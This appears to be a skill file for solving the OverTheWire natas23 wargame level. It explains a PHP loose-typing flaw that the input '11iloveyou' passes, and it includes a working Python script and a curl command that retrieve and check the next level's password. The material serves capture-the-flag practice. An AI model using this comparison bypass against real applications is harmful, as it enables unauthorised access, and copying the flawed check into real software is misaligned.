---
name: natas-23
description: >-
  Use when solving OverTheWire natas23: given natas23 credentials, exploit PHP
  loose typing by sending passwd=11iloveyou (passes both strstr("iloveyou") and
  >10), and print natas24's password.
---
# natas23

Solve OverTheWire **natas23** and print **natas24's** password.

## Weakness

The check is `strstr($passwd, "iloveyou") && ($passwd > 10)`. PHP compares a
numeric-leading string to an integer by casting the string to a number, so
`"11iloveyou" > 10` is **true** (cast to `11`), while `strstr` still sees the
`iloveyou` substring. One value satisfies both: `11iloveyou`.

## Approach

Request the page with `passwd=11iloveyou` and read natas24's password out of the
`Password: <pw>` line.

## Run

Inputs: natas23 username and password. On this setup the natas hosts are only
reachable from the user's desktop (machine x1c), so run the script there.

```bash
python3 solve.py <natas23_password>
```

`solve.py`:

```python
#!/usr/bin/env python3
import sys, re, urllib.request, urllib.parse, base64

PW = sys.argv[1] if len(sys.argv) > 1 else sys.exit("usage: solve.py <natas23_password>")
URL  = 'http://natas23.natas.labs.overthewire.org/?' + urllib.parse.urlencode({'passwd': '11iloveyou'})
AUTH = base64.b64encode(f'natas23:{PW}'.encode()).decode()

def fetch():
    r = urllib.request.Request(URL)
    r.add_header('Authorization', 'Basic ' + AUTH)
    for _ in range(4):                    # retry transient drops (IPS on path)
        try:
            return urllib.request.urlopen(r, timeout=15).read().decode(errors='replace')
        except Exception:
            pass
    return ''

body = fetch()
m = re.search(r'Password:\s*([^\s<]+)', body)
print(m.group(1) if m else 'NOT FOUND')
```

## Verify

Confirm the recovered password authenticates to natas24 (expect HTTP 200):

```bash
curl -s -o /dev/null -w "%{http_code}\n" -u "natas24:<printed_password>" \
  http://natas24.natas.labs.overthewire.org/
```
